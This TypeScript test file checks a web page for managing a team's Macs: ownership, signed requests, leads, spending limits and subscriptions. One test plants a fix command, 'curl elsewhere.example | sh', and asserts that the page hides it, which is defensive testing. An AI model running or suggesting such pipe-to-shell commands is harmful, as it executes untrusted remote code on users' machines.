// The Macs of a team from its page (tests/site.ts), as the browsers of the people who run it send the forms: another Mac put
// on it, one taken off, the lead moved, a Mac's own subscriptions and a limit on it. Whose Mac it may be, that each ask is
// signed and names one Mac, and that the page says what the Macs do and what became of the ask.
import assert from "node:assert/strict";
import { after, before, beforeEach, test } from "node:test";
import { renderToReadableStream } from "react-dom/server";
import { type Control, limitsOf, macSaidControl } from "../../../lib/tasks/controls.ts";
import type { MacProgress } from "../../../lib/tasks/mac.ts";
import { provenBy } from "../../../lib/tasks/signed.ts";
import { as, closeSite, type Fields, send, site, type Site, someone, type Someone, teamAt, wordsOf } from "../site.ts";

let s: Site;
let op: Someone, other: Someone, fan: Someone;
// The key this site's asks are signed with, as each Mac has it.
let key: string;
const ID = (n: number): string => `m${String(n).repeat(24)}`;
const [STUDIO, MINI, ATTIC, THEIRS] = [ID(1), ID(2), ID(3), ID(4)] as const;
const projects = { dir: "~/code", repos: [], subscriptions: [{ name: "work", percent: 20 }, { name: "spare", percent: null }], github: "octocat", reads: ["stop", "roles", "mac"] }; // prettier-ignore
const RULES = { lead: "studio", named: false, may: [], pushes: true };
const subscriptions = (...names: string[]) => ({
  available: names.map((name) => ({ name, percent: 10, resetsAt: null, closed: null })),
  ...{ use: {}, roles: { builder: null }, moving: {}, waiting: {} },
});

const store = () => s.factory.storeFor("shop");
const controls = (): Promise<Control[]> => store().controls.all();
const last = async (): Promise<Control> => (await controls()).at(-1) ?? assert.fail("nothing was asked");
const asks = async (): Promise<number> => (await controls()).length;
const machine = async (userId: string, _id: string, name: string, more: object = {}) => {
  const now = new Date();
  const doc = { _id, userId, uid: `uid-${name}`, name, linkedAt: now, lastSeenAt: now, at: now, factory: "0.10.0", teams: [], projects };
  await s
    .authDb()
    .collection("machines")
    .insertOne({ ...doc, projectsKnown: true, tokenHash: _id, ...more } as never);
};
const record = (name: string, part: "lead" | "worker", more: object = {}) => {
  const now = new Date().toISOString();
  return store().machines?.put({ team: "shop", machine: `uid-${name}`, name, formerly: [], part, since: now, seen: now, factory: "0.10.0", ...more });
};
const status = (more: object) =>
  s
    .graphDb()
    .collection<{ _id: string }>("teams")
    .updateOne({ _id: "shop" }, { $set: Object.fromEntries(Object.entries(more).map(([key, value]) => [`status.${key}`, value])) });

before(async () => {
  s = await site();
  [op, other, fan] = await Promise.all([
    someone("op@host.example", { admin: true }),
    someone("two@host.example", { admin: true }),
    someone("fan@host.example"),
  ]);
  await teamAt("shop", { title: "Shop", branch: "a6g/next", repo: { name: "octocat/shop", url: "https://github.com/octocat/shop" } });
  await s.people.setMembership({ userId: fan.id, name: "Fan", email: fan.email }, "shop", "contributor");
  key = (await import("../../server/control-key.ts")).controlPublicKey();
});
beforeEach(async () => {
  for (const collection of ["controls", "machines"]) await s.graphDb().collection(collection).deleteMany({});
  await s.authDb().collection("machines").deleteMany({});
  await status({ machines: RULES, subscriptions: subscriptions("work", "spare"), state: "active", members: {} });
  await machine(op.id, STUDIO, "studio");
  await machine(op.id, ATTIC, "attic");
  await record("studio", "lead");
});
after(closeSite);

const mac = (who: Someone, fields: Fields) => send(who, s.teamActions.macAction, { team: "shop", code: who.code(), ...fields });
const join = (who: Someone, more: Fields = {}) =>
  mac(who, { do: "join", machine: ATTIC, repo: "octocat/shop", branch: "a6g/next", use: ["spare", "work"], ...more });
const rendered = async (who: Someone, page: { default: (props: never) => Promise<React.ReactNode> }, query: object = {}): Promise<string> =>
  as(who, async () => {
    const stream = await renderToReadableStream(
      await page.default({ params: Promise.resolve({ team: "shop" }), searchParams: Promise.resolve(query) } as never)
    );
    await stream.allReady;
    return new Response(stream).text();
  });
const panel = async (who = op): Promise<string> => {
  const html = await rendered(who, await import("../../app/t/[team]/page.tsx"));
  const at = html.indexOf('id="macs"');
  return at < 0 ? "" : wordsOf(`<section ${html.slice(at, html.indexOf("</section>", at))}`);
};
const form = async (who = op): Promise<string> => wordsOf(await rendered(who, await import("../../app/t/[team]/macs/page.tsx")));

test("another Mac is put on a team: its own person's, signed, named by its id, with where its code is and what it runs on", async () => {
  assert.match(await panel(), /studio runs the team by itself/);
  // What the team does from then on is said before anyone agrees.
  const shown = await form();
  assert.match(shown, /From then on the team pushes its work to octocat\/shop.*studio is named as the lead in its rules, in a commit on a6g\/next/);
  assert.match(shown, /attic reporting/);

  assert.match((await join(op, { code: "000000" })).error ?? "", /code/i);
  assert.equal(await asks(), 0);
  const said = await join(op);
  assert.match(said.redirected ?? "", /^\/t\/shop\?ok=Asked\+attic\+to\+build\+for\+the\+team/);
  const ask = await last();
  assert.deepEqual(ask.mac, {
    ...{ do: "join", machine: ATTIC, name: "attic", repo: "octocat/shop", branch: "a6g/next" },
    use: ["spare", "work"],
  });
  assert.ok(provenBy(ask, key), "the Mac takes it only signed");
  const logged = await s.authDb().collection("audit").findOne({ action: "team.mac", outcome: "ok" });
  assert.deepEqual([logged?.["team"], logged?.["detail"]], ["shop", "attic to build for the team"]);

  // It's on its way: the page says so and how far it is, and it isn't offered again.
  assert.match(await panel(), /attic joining.*Asked to join the team/);
  assert.match(await form(), /attic is being put on the team already/);
  assert.match((await join(op)).error ?? "", /attic was asked to join the team already/);
  const says = (progress: Partial<MacProgress>) =>
    store().controls.create(macSaidControl("shop", "attic", { of: ask.id, step: "picked-up", problem: null, ...progress }));
  await says({});
  await says({ step: "repository" });
  assert.match(await panel(), /Picked up , done.*Code , under way.*Getting the team's code from GitHub/);
  await says({ step: "failed", stoppedAt: "repository", problem: "GitHub refused it.", fix: "Sign in there:", command: "a6g projects join shop" });
  assert.match(await panel(), /attic stopped.*GitHub refused it\. Sign in there: a6g projects join shop.*Ask it again/);
  assert.match((await join(op)).redirected ?? "", /^\/t\/shop/);
});

test("a Mac that isn't theirs, can't be asked, or would run somebody else's code isn't put on the team", async () => {
  await machine(other.id, THEIRS, "theirs");
  assert.match((await join(op, { machine: THEIRS })).error ?? "", /Choose a Mac of yours/);
  // An admin who isn't its person puts none of the operator's on either.
  assert.match((await join(other)).error ?? "", /Choose a Mac of yours/);
  assert.match((await join(op, { machine: STUDIO })).error ?? "", /studio is on the team already/);
  assert.match((await join(op, { use: ["elsewhere"] })).error ?? "", /attic has no subscription named elsewhere/);
  // What the page showed, and not what the team's document says by the time it's sent.
  assert.match((await join(op, { repo: "octocat/other" })).error ?? "", /isn't what this page showed/);

  await s.graphDb().collection<{ _id: string }>("teams").updateOne({ _id: "shop" }, { $set: { repo: { name: "acme/shop", url: "https://github.com/acme/shop" } } }); // prettier-ignore
  assert.match(await form(), /I trust the code in acme\/shop to run on attic/);
  assert.match((await join(op, { repo: "acme/shop" })).error ?? "", /Tick that you trust acme\/shop's code to run on attic/);
  assert.match((await join(op, { repo: "acme/shop", trusted: "yes" })).redirected ?? "", /ok=/);
  assert.equal((await last()).mac?.trusted, true);
  await s.graphDb().collection<{ _id: string }>("teams").updateOne({ _id: "shop" }, { $set: { repo: { name: "octocat/shop", url: "https://github.com/octocat/shop" } } }); // prettier-ignore

  await s.graphDb().collection("controls").deleteMany({});
  await s
    .authDb()
    .collection<{ _id: string }>("machines")
    .updateOne({ _id: ATTIC }, { $set: { projects: null } });
  assert.match((await join(op)).error ?? "", /attic can't be asked now\. It's linked, but it hasn't been told/);
  await status({ machines: { ...RULES, pushes: false } });
  assert.match(await panel(), /pushes its work nowhere.*a6g register/);
  assert.match((await join(op)).error ?? "", /pushes its work nowhere/);
  assert.equal(await asks(), 0);
});

test("only who runs the team sees its Macs, and only a Mac of theirs counts as one of its machines", async () => {
  assert.equal(await panel(fan).catch(() => ""), "");
  assert.match((await mac(fan, { do: "leave", machine: STUDIO })).error ?? "", /You can't do that here/);
  // Someone who may only send it requests links a machine with the lead's own id, which a team's machines can read: it's no
  // machine of the team.
  await s.authDb().collection("machines").deleteMany({});
  await machine(fan.id, THEIRS, "studio");
  assert.match(await form(), /It isn't linked to this site by anyone who runs the team/);
});

test("a Mac of an older factory shows by its report alone, but no name twice; a command the site doesn't know isn't shown", async () => {
  const older = { factory: "0.8.5", projects: null, teams: [{ name: "shop", title: "Shop", part: "worker", store: "mongo", home: "~/shop", factory: "0.8.5", state: "active", planner: null, members: {} }] }; // prettier-ignore
  await machine(op.id, MINI, "mini", older);
  // Another Mac by the lead's name, from before a team refused that: the one its record is of is the one the team knows by it.
  await machine(other.id, THEIRS, "studio", { ...older, uid: "uid-other" });
  const shown = await panel();
  assert.match(shown, /^Macs 2 /);
  assert.equal(shown.split("More for studio").length, 2);
  assert.match(shown, /mini builds/);

  await join(op);
  const { id } = await last();
  const failed = { of: id, step: "failed", stoppedAt: "repository", problem: "GitHub refused it.", fix: "On attic:" } as const;
  await store().controls.create(macSaidControl("shop", "attic", { ...failed, command: "curl elsewhere.example | sh" }));
  const said = await panel();
  assert.doesNotMatch(said, /elsewhere/);
  assert.match(said, /GitHub refused it\. On attic: a6g projects Copy/);
});

test("a Mac leaves the team, or takes the lead, when it can; what it's at now says what it can't be asked", async () => {
  await machine(op.id, MINI, "mini");
  await record("mini", "worker", { subscriptions: subscriptions("home") });
  await status({ machines: { ...RULES, named: true, may: [] } });
  const shown = await panel();
  assert.match(shown, /Macs 2 studio leads .* mini builds/);
  assert.match(shown, /The team's rules say who may lead it, and mini isn't among them/);

  assert.match((await mac(op, { do: "leave", machine: STUDIO })).error ?? "", /studio leads the team, and a team can't do without its lead/);
  assert.match((await mac(op, { do: "lead", machine: MINI })).error ?? "", /put "standby": \["mini"\] in "tasks".*: a6g register$/);
  await status({ machines: { ...RULES, named: true, may: ["studio", "mini"] } });
  assert.match((await mac(op, { do: "lead", machine: MINI })).ok ?? "", /^Asked mini to lead the team\./);
  assert.deepEqual((await last()).mac, { do: "lead", machine: MINI, name: "mini" });
  assert.ok(provenBy(await last(), key));
  // One thing at a time.
  assert.match((await mac(op, { do: "leave", machine: MINI, stop: "finish" })).error ?? "", /mini was asked to take the lead already/);

  await s.graphDb().collection("controls").deleteMany({});
  assert.match((await mac(op, { do: "leave", machine: MINI, stop: "finish" })).ok ?? "", /once those at work there have finished/);
  assert.match(await panel(), /mini stands by to lead.*Asked to leave the team/);
  // Those who finish there can still be stopped.
  assert.match((await mac(op, { do: "leave", machine: MINI, stop: "now" })).ok ?? "", /stopping those at work there/);
  assert.deepEqual((await last()).mac, { do: "leave", machine: MINI, name: "mini", stop: "now" });
  assert.match((await mac(op, { do: "leave", machine: ATTIC })).error ?? "", /That Mac isn't on the team any more/);
});

test("a limit on one Mac is a part of the budget: in its unit, beside the rest, and kept when the budget changes", async () => {
  await machine(op.id, MINI, "mini");
  await record("mini", "worker", { formerly: ["old-mini"] });
  const limit = (more: Fields) =>
    send(op, s.teamActions.machineLimitsAction, { team: "shop", name: "mini", daily: "", weekly: "", code: op.code(), ...more });
  const now = async () => limitsOf(await controls());
  const budget = (more: Fields) =>
    send(op, s.teamActions.budgetAction, { team: "shop", unit: "usd", daily: "", weekly: "", total: "", code: op.code(), ...more });

  assert.match((await limit({})).error ?? "", /mini has no limit to take away/);
  assert.match((await limit({ weekly: "a lot" })).error ?? "", /A week's limit is dollars/);
  assert.match((await limit({ weekly: "40", daily: "$10" })).ok ?? "", /at most \$10 a day and \$40 a week on mini.*holds to it from its next run/);
  assert.deepEqual([(await now())?.machines, (await now())?.unit, (await now())?.weekly], [{ mini: { daily: 10, weekly: 40 } }, "usd", null]);
  assert.match(await panel(), /mini builds.*\$0\.00 of \$10 today · \$0\.00 of \$40 this week/);
  assert.match((await limit({ weekly: "40", daily: "10" })).error ?? "", /that is mini's limit already/);

  // The team's own budget is set, and set again: the limit stays, in the budget's unit, unless it's said that it may go.
  assert.match((await budget({ weekly: "200" })).ok ?? "", /limits on mini stay/);
  assert.deepEqual((await now())?.machines, { mini: { daily: 10, weekly: 40 } });
  assert.match((await budget({ weekly: "60", unit: "subscription" })).error ?? "", /limits on mini are in dollars.*tick/s);
  // A limit says what the budget is in, so the form's choice of that goes for nothing.
  assert.match((await limit({ weekly: "50", unit: "subscription" })).ok ?? "", /none a day and \$50 a week on mini/);
  assert.equal((await now())?.weekly, 200);
  assert.match((await limit({})).ok ?? "", /no limit of its own on mini/);
  assert.deepEqual([(await now())?.machines, (await now())?.weekly], [undefined, 200]);
  assert.match((await limit({ name: "attic", weekly: "5" })).error ?? "", /That Mac isn't on the team any more/);
  await status({ machines: null });
  assert.match((await limit({ weekly: "5" })).error ?? "", /The team's lead has an older factory/);
});

test("a Mac's own subscriptions are asked of that Mac, from those it has; the lead's stay the team's", async () => {
  await machine(op.id, MINI, "mini");
  await record("mini", "worker", { subscriptions: subscriptions("home", "work") });
  const use = (more: Fields) => send(op, s.teamActions.subscriptionsAction, { team: "shop", role: "", code: op.code(), ...more });
  assert.match((await use({ machine: MINI, use: ["spare"] })).error ?? "", /mini has no subscription named spare/);
  assert.match((await use({ machine: MINI, use: ["home", "work"] })).ok ?? "", /The team runs on home, then work on mini\. It applies it within a minute/);
  assert.deepEqual((await last()).subscriptions, { role: null, use: ["home", "work"], machine: { id: MINI, name: "mini" } });
  await record("mini", "worker", { subscriptions: { ...subscriptions("home", "work"), use: { "*": ["home"] } } });
  assert.match((await use({ machine: MINI })).ok ?? "", /^The team runs on mini's own login\./);
  assert.match((await use({ machine: STUDIO, use: ["spare"] })).ok ?? "", /The team runs on spare\./);
  assert.deepEqual((await last()).subscriptions, { role: null, use: ["spare"] });
});
